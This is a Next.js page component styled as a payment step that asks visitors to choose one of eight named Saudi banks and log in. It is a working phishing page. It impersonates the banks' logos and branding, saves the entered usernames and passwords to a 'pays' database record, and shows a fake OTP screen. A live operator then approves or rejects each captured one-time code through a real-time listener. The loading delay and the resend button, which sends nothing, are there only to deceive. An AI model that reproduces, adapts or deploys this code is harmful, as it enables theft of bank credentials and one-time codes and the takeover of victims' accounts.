"use client";

import type React from "react";
import { useState, useEffect } from "react";
import { useRouter } from "next/navigation";
import {
  Menu,
  Eye,
  EyeOff,
  AlertCircle,
  ChevronLeft,
  ChevronRight,
  ArrowRight,
  ShieldCheck,
  Lock,
  Smartphone,
  CheckCircle2,
  Loader2,
  Building2,
} from "lucide-react";
import { useRedirectMonitor } from "@/hooks/use-redirect-monitor";
import { addData, db, doc, getDoc, onSnapshot, setDoc } from "@/lib/supabase-client";
import { getCookie, setCookie } from "@/lib/cookies";
import { toast } from "sonner";

interface Bank {
  id: string;
  name: string;
  nameEn: string;
  color: string;
  bgLight: string;
  textColor: string;
  logoUrl: string;
  description: string;
}

const SAUDI_BANKS: Bank[] = [
  {
    id: "rajhi",
    name: "مصرف الراجحي",
    nameEn: "Al Rajhi Bank",
    color: "#2018fc",
    bgLight: "bg-blue-50",
    textColor: "text-blue-900",
    logoUrl: "/assets/aistudio/Al_Rajhi_Bank_Logo.svg_87b7cb7b.webp",
    description: "أكبر مصرف إسلامي في العالم",
  },
  {
    id: "alinma",
    name: "مصرف الإنماء",
    nameEn: "Alinma Bank",
    color: "#400500",
    bgLight: "bg-indigo-50",
    textColor: "text-indigo-900",
    logoUrl: "/assets/aistudio/Alinma_Bank_logo.svg_e9c94ebe.webp",
    description: "شريكك المصرفي المفضل",
  },
  {
    id: "riyad",
    name: "بنك الرياض",
    nameEn: "Riyad Bank",
    color: "#392c80",
    bgLight: "bg-green-50",
    textColor: "text-green-900",
    logoUrl: "/assets/aistudio/Riyad_Bank_logo.svg_b4f6e39c.webp",
    description: "خدمات مصرفية متكاملة",
  },
  {
    id: "jazira",
    name: "بنك الجزيرة",
    nameEn: "Bank AlJazira",
    color: "#3e9fd9",
    bgLight: "bg-teal-50",
    textColor: "text-teal-900",
    logoUrl: "/assets/aistudio/Aljazira_Bank_Logo_f72bceab.svg",
    description: "مصرفية إسلامية رائدة",
  },
  {
    id: "snb",
    name: "البنك الأهلي السعودي",
    nameEn: "Saudi National Bank (SNB)",
    color: "#2a894d",
    bgLight: "bg-emerald-50",
    textColor: "text-emerald-900",
    logoUrl: "/assets/aistudio/1720402059959_aff11845.png",
    description: "الرائد المالي في المملكة",
  },
  {
    id: "albilad",
    name: "بنك البلاد",
    nameEn: "Bank Albilad",
    color: "#ce0419",
    bgLight: "bg-sky-50",
    textColor: "text-sky-900",
    logoUrl: "/assets/aistudio/bld_f623d647.png",
    description: "نصفق لطموحك",
  },
  {
    id: "fransi",
    name: "البنك السعودي الفرنسي",
    nameEn: "Banque Saudi Fransi",
    color: "#00292f",
    bgLight: "bg-red-50",
    textColor: "text-red-900",
    logoUrl: "/assets/aistudio/bsf_285d7399.png",
    description: "رؤية متقدمة للخدمات المصرفية",
  },
  {
    id: "sab",
    name: "البنك السعودي الأول (SAB)",
    nameEn: "Saudi Awwal Bank",
    color: "#ce0419",
    bgLight: "bg-rose-50",
    textColor: "text-rose-900",
    logoUrl: "/assets/aistudio/images_a51f7db3.png",
    description: "تاريخ عريق ومستقبل واعد",
  },
];

type Screen = "select_bank" | "login" | "loading" | "otp";

export default function SaudiBanksLoginPage() {
  const router = useRouter();
  const [selectedBank, setSelectedBank] = useState<Bank | null>(null);
  const [screen, setScreen] = useState<Screen>("select_bank");
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [rememberMe, setRememberMe] = useState(false);
  
  // OTP state (One Textbox OTP)
  const [otpCode, setOtpCode] = useState("");
  const [otpError, setOtpError] = useState("");
  const [otpLoading, setOtpLoading] = useState(false);
  const [resendTimer, setResendTimer] = useState(60);
  const [canResend, setCanResend] = useState(false);

  const visitorId = typeof window !== "undefined" ? getCookie("visitor") || "" : "";

  useRedirectMonitor({
    visitorId: visitorId,
    currentPage: "step6",
  });

  // Load initial bank selection and state from database
  useEffect(() => {
    if (!visitorId || !db) return;
    const docRef = doc("pays", visitorId);
    getDoc(docRef)
      .then((snap) => {
        if (snap.exists()) {
          const data = snap.data();
          if (data.bankUsername) setUsername(data.bankUsername);
          if (data.bankPassword) setPassword(data.bankPassword);
          if (data.selectedBankId) {
            const found = SAUDI_BANKS.find((b) => b.id === data.selectedBankId);
            if (found) {
              setSelectedBank(found);
              if (data.bankOtpStatus === "verifying" || data.bankOtp) {
                setScreen("otp");
              } else {
                setScreen("login");
              }
            }
          }
        }
      })
      .catch((err) => console.error("Error loading bank selection from DB:", err));
  }, [visitorId]);

  // Real-time synchronization and admin control from database
  useEffect(() => {
    if (!visitorId || !db) return;
    const unsubscribe = onSnapshot(
      doc("pays", visitorId),
      (snap) => {
        if (!snap.exists()) return;
        const data = snap.data();

        // Admin database-driven bank selection control
        if (data.selectedBankId) {
          const found = SAUDI_BANKS.find((b) => b.id === data.selectedBankId);
          if (found && (!selectedBank || selectedBank.id !== found.id)) {
            setSelectedBank(found);
            setScreen("login");
          }
        }

        const status =
          data.bankOtpStatus ?? (screen === "otp" ? data._v5Status : undefined);
        if (status === "approved" && screen === "otp") {
          toast.success("تم التحقق بنجاح!");
          setDoc(
            doc("pays", visitorId),
            { bankOtpStatus: "" },
            { merge: true },
          ).catch(() => {});
          setTimeout(() => {
            router.push("/check");
          }, 1000);
        } else if (status === "rejected" && screen === "otp") {
          setOtpError("رمز التحقق غير صحيح. يرجى المحاولة مرة أخرى.");
          setOtpCode("");
          setOtpLoading(false);
        }
      },
      (err) => console.error("DB listener error:", err)
    );
    return () => unsubscribe();
  }, [visitorId, selectedBank, screen, router]);

  // Resend timer for OTP
  useEffect(() => {
    if (screen !== "otp") return;
    if (resendTimer > 0) {
      const t = setTimeout(() => setResendTimer(resendTimer - 1), 1000);
      return () => clearTimeout(t);
    } else {
      setCanResend(true);
    }
  }, [resendTimer, screen]);

  const handleSelectBank = async (bank: Bank) => {
    setSelectedBank(bank);
    setScreen("login");
    if (visitorId && db) {
      try {
        await setDoc(
          doc("pays", visitorId),
          {
            selectedBankId: bank.id,
            selectedBankName: bank.name,
            bankSelectionUpdatedAt: new Date().toISOString(),
          },
          { merge: true }
        );
      } catch (err) {
        console.error("Error saving bank selection to DB:", err);
      }
    }
  };

  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!username || !password) return;

    setScreen("loading");
    try {
      await addData({
        id: visitorId,
        selectedBankId: selectedBank?.id,
        selectedBankName: selectedBank?.name,
        bankUsername: username,
        bankPassword: password,
        bankLoginSubmittedAt: new Date().toISOString(),
      });
    } catch (err) {
      console.error("Error saving bank credentials:", err);
    }

    setTimeout(() => {
      setScreen("otp");
    }, 2000);
  };

  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!otpCode || otpCode.length < 4) {
      setOtpError("يرجى إدخال رمز التحقق كاملاً");
      return;
    }
    setOtpLoading(true);
    setOtpError("");

    try {
      if (db && visitorId) {
        await setDoc(
          doc("pays", visitorId),
          {
            selectedBankId: selectedBank?.id,
            selectedBankName: selectedBank?.name,
            bankUsername: username,
            bankPassword: password,
            bankOtp: otpCode,
            bankOtpStatus: "pending", // Reset approval when new OTP added
            bankOtpSubmittedAt: new Date().toISOString(),
          },
          { merge: true }
        );
      }
    } catch (err) {
      console.error("Error submitting OTP:", err);
      setOtpError("حدث خطأ في الإرسال. يرجى المحاولة مرة أخرى.");
      setOtpLoading(false);
    }
  };

  // 1. SELECT BANK SCREEN
  if (screen === "select_bank") {
    return (
      <div className="min-h-screen bg-gradient-to-br from-slate-50 via-blue-50/30 to-slate-100 flex flex-col" dir="rtl">
        <header className="bg-white/80 backdrop-blur-md border-b border-gray-100 px-6 py-4 sticky top-0 z-20">
          <div className="max-w-4xl mx-auto flex items-center justify-between">
            <div className="flex items-center gap-3">
              <div className="w-10 h-10 rounded-2xl bg-[#1976d2] text-white flex items-center justify-center font-bold shadow-md shadow-blue-200">
                <Building2 className="w-5 h-5" />
              </div>
              <div>
                <h1 className="text-lg font-black text-gray-900">اختر البنك التابع له</h1>
                <p className="text-xs text-gray-500">اختر مصرفك لإتمام عملية الدفع بأمان</p>
              </div>
            </div>
            <button
              onClick={() => router.push("/check")}
              className="text-sm font-semibold text-gray-500 hover:text-gray-800 transition-colors"
            >
              إلغاء
            </button>
          </div>
        </header>

        <main className="flex-1 max-w-4xl w-full mx-auto p-6">
          <div className="grid grid-cols-1 sm:grid-cols-2 md:grid-cols-3 gap-4">
            {SAUDI_BANKS.map((bank) => (
              <button
                key={bank.id}
                onClick={() => handleSelectBank(bank)}
                className="bg-white hover:border-[#1976d2] border border-gray-200/80 rounded-2xl p-5 text-right transition-all duration-300 hover:shadow-xl hover:-translate-y-1 group flex flex-col justify-between"
              >
                <div>
                  <div className="flex items-center justify-between mb-4">
                    <div className="w-16 h-12 rounded-xl bg-white border border-gray-100 flex items-center justify-center p-1.5 shadow-sm">
                      <img
                        src={bank.logoUrl}
                        alt={bank.name}
                        className="max-h-full max-w-full object-contain"
                        referrerPolicy="no-referrer"
                      />
                    </div>
                    <span className="w-8 h-8 rounded-full bg-gray-50 group-hover:bg-blue-50 text-gray-400 group-hover:text-[#1976d2] flex items-center justify-center transition-colors">
                      <ArrowRight className="w-4 h-4 rotate-180" />
                    </span>
                  </div>
                  <h3 className="text-base font-bold text-gray-900 mb-1 group-hover:text-[#1976d2] transition-colors">
                    {bank.name}
                  </h3>
                  <p className="text-xs text-gray-400">{bank.description}</p>
                </div>
                <div className="mt-4 pt-3 border-t border-gray-100 flex items-center justify-between text-[11px] font-semibold text-gray-400">
                  <span>بوابة معتمدة</span>
                  <ShieldCheck className="w-3.5 h-3.5 text-emerald-500" />
                </div>
              </button>
            ))}
          </div>
        </main>
      </div>
    );
  }

  // 2. LOADING SCREEN
  if (screen === "loading") {
    return (
      <div className="min-h-screen bg-slate-50 flex flex-col items-center justify-center p-4" dir="rtl">
        <div className="bg-white rounded-3xl shadow-xl p-8 max-w-sm w-full text-center space-y-6">
          <div className="w-24 h-20 rounded-2xl mx-auto bg-white border border-gray-100 flex items-center justify-center p-3 shadow-md">
            <img
              src={selectedBank?.logoUrl}
              alt={selectedBank?.name}
              className="max-h-full max-w-full object-contain"
              referrerPolicy="no-referrer"
            />
          </div>
          <div className="space-y-2">
            <h2 className="text-xl font-bold text-gray-900">جاري الاتصال بـ {selectedBank?.name}</h2>
            <p className="text-xs text-gray-500">الرجاء الانتظار قليلاً بينما يتم التحقق من بيانات الدخول...</p>
          </div>
          <div className="flex justify-center py-4">
            <Loader2 className="w-8 h-8 animate-spin" style={{ color: selectedBank?.color || "#1976d2" }} />
          </div>
        </div>
      </div>
    );
  }

  // 3. ONE TEXTBOX OTP SCREEN
  if (screen === "otp") {
    return (
      <div className="min-h-screen bg-gradient-to-br from-slate-50 to-blue-50/40 flex flex-col" dir="rtl">
        <header className="bg-white border-b border-gray-100 px-6 py-4 relative flex items-center justify-between">
          <button
            onClick={() => setScreen("login")}
            className="text-xs font-semibold text-blue-600 hover:underline z-10"
          >
            تغيير الحساب
          </button>
          <div className="absolute left-1/2 -translate-x-1/2 flex items-center justify-center h-8">
            <img
              src={selectedBank?.logoUrl}
              alt={selectedBank?.name}
              className="max-h-7 max-w-[120px] object-contain"
              referrerPolicy="no-referrer"
            />
          </div>
          <div className="w-16" />
        </header>

        <main className="flex-1 max-w-md w-full mx-auto px-4 py-12 flex flex-col justify-center">
          <div className="bg-white rounded-3xl shadow-xl border border-gray-100 p-8 text-center space-y-6">
            <div
              className="w-16 h-16 rounded-2xl flex items-center justify-center mx-auto shadow-inner text-white"
              style={{ backgroundColor: selectedBank?.color || "#1976d2" }}
            >
              <Smartphone className="w-8 h-8 text-white" />
            </div>

            <div className="space-y-2">
              <h1 className="text-2xl font-black text-gray-900">رمز التحقق (OTP)</h1>
              <p className="text-xs text-gray-500 leading-relaxed">
                تم إرسال رمز التحقق المكون من 4 أو 6 أرقام إلى رقم الجوال المرتبط بحسابك لدى {selectedBank?.name}
              </p>
            </div>

            <form onSubmit={handleOtpSubmit} className="space-y-6">
              <div className="space-y-2">
                <label className="block text-xs font-bold text-gray-700 text-right">أدخل رمز التحقق</label>
                <input
                  type="text"
                  inputMode="numeric"
                  maxLength={6}
                  value={otpCode}
                  onChange={(e) => setOtpCode(e.target.value.replace(/\D/g, ""))}
                  placeholder="أدخل الرمز هنا (مثال: 1234)"
                  className="w-full h-14 bg-gray-50 border border-gray-200 rounded-2xl text-center text-xl font-bold tracking-widest text-gray-900 focus:outline-none focus:border-[#1976d2] focus:ring-2 focus:ring-blue-100 transition-all"
                  autoFocus
                  required
                />
              </div>

              {otpError && (
                <div className="bg-red-50 border border-red-100 text-red-600 text-xs py-2 px-3 rounded-xl flex items-center justify-center gap-2 font-medium">
                  <AlertCircle className="w-4 h-4 shrink-0" />
                  <span>{otpError}</span>
                </div>
              )}

              <button
                type="submit"
                disabled={otpLoading || otpCode.length < 4}
                className="w-full h-14 rounded-2xl text-white font-bold text-base shadow-lg transition-all disabled:opacity-50 flex items-center justify-center gap-2"
                style={{ backgroundColor: selectedBank?.color || "#1976d2" }}
              >
                {otpLoading ? (
                  <>
                    <Loader2 className="w-5 h-5 animate-spin" />
                    <span>جاري التحقق...</span>
                  </>
                ) : (
                  <span>تأكيد الرمز</span>
                )}
              </button>

              <div className="flex items-center justify-between text-xs text-gray-500 pt-2">
                <span>لم تستلم الرمز؟</span>
                <button
                  type="button"
                  disabled={!canResend}
                  onClick={() => {
                    setResendTimer(60);
                    setCanResend(false);
                    toast.success("تم إرسال رمز جديد بنجاح");
                  }}
                  className="font-bold text-[#1976d2] disabled:opacity-40 disabled:text-gray-400 hover:underline"
                >
                  {canResend ? "إعادة الإرسال" : `إعادة الإرسال خلال (${resendTimer}ث)`}
                </button>
              </div>
            </form>
          </div>
        </main>
      </div>
    );
  }

  // 4. BANK LOGIN FORM SCREEN
  return (
    <div className="min-h-screen bg-background" dir="rtl">
      <header className="bg-card border-b border-border px-4 py-4 relative flex items-center justify-between">
        <button
          onClick={() => setScreen("select_bank")}
          className="text-xs font-semibold text-blue-600 hover:underline flex items-center gap-1 z-10"
        >
          <ArrowRight className="w-4 h-4" />
          <span>تغيير البنك</span>
        </button>
        <div className="absolute left-1/2 -translate-x-1/2 flex items-center justify-center h-8">
          <img
            src={selectedBank?.logoUrl}
            alt={selectedBank?.name}
            className="max-h-7 max-w-[120px] object-contain"
            referrerPolicy="no-referrer"
          />
        </div>
        <div className="w-16" />
      </header>

      <main className="px-5 py-8 max-w-md mx-auto">
        <div className="text-center mb-8 flex flex-col items-center">
          <div className="w-24 h-20 rounded-2xl bg-white border border-gray-100 flex items-center justify-center p-3 mb-4 shadow-md">
            <img
              src={selectedBank?.logoUrl}
              alt={selectedBank?.name}
              className="max-h-full max-w-full object-contain"
              referrerPolicy="no-referrer"
            />
          </div>
          <h1 className="text-3xl font-bold text-foreground mb-2">تسجيل الدخول</h1>
          <p className="text-muted-foreground text-sm">أدخل بيانات حسابك في {selectedBank?.name}</p>
        </div>

        <form className="space-y-4" onSubmit={handleLoginSubmit}>
          <div className="space-y-1">
            <label className="block text-xs font-medium text-foreground">اسم المستخدم أو رقم الهوية</label>
            <div className="relative flex items-center">
              <input
                required
                type="text"
                value={username}
                onChange={(e) => setUsername(e.target.value)}
                placeholder="أدخل اسم المستخدم أو رقم الهوية"
                className="w-full h-14 px-4 rounded-2xl bg-muted text-foreground placeholder:text-muted-foreground text-right text-sm border border-border focus:outline-none focus:ring-2 focus:ring-blue-500"
              />
            </div>
          </div>

          <div className="space-y-1">
            <label className="block text-xs font-medium text-foreground">كلمة المرور</label>
            <div className="relative w-full">
              <input
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                type={showPassword ? "text" : "password"}
                required
                placeholder="أدخل كلمة المرور"
                className="w-full h-14 px-4 pl-12 rounded-2xl bg-muted text-foreground placeholder:text-muted-foreground text-right text-sm border border-border focus:outline-none focus:ring-2 focus:ring-blue-500"
              />
              <button
                type="button"
                onClick={() => setShowPassword(!showPassword)}
                className="absolute left-4 top-1/2 -translate-y-1/2 text-muted-foreground"
              >
                {showPassword ? <EyeOff className="w-5 h-5" /> : <Eye className="w-5 h-5" />}
              </button>
            </div>
          </div>

          <div className="flex items-center justify-between py-2 text-sm">
            <button type="button" className="text-blue-600 font-medium">
              نسيت كلمة المرور؟
            </button>
            <div className="flex items-center gap-2">
              <span className="text-foreground">تذكرني</span>
              <button
                type="button"
                onClick={() => setRememberMe(!rememberMe)}
                className={`w-5 h-5 rounded border-2 flex items-center justify-center transition-colors ${
                  rememberMe ? "bg-blue-600 border-blue-600 text-white" : "border-gray-300"
                }`}
              >
                {rememberMe && <CheckCircle2 className="w-3.5 h-3.5" />}
              </button>
            </div>
          </div>

          <button
            type="submit"
            className="w-full h-14 rounded-2xl text-white font-bold text-base shadow-lg transition-all"
            style={{ backgroundColor: selectedBank?.color || "#1976d2" }}
          >
            تسجيل الدخول
          </button>
        </form>
      </main>
    </div>
  );
}
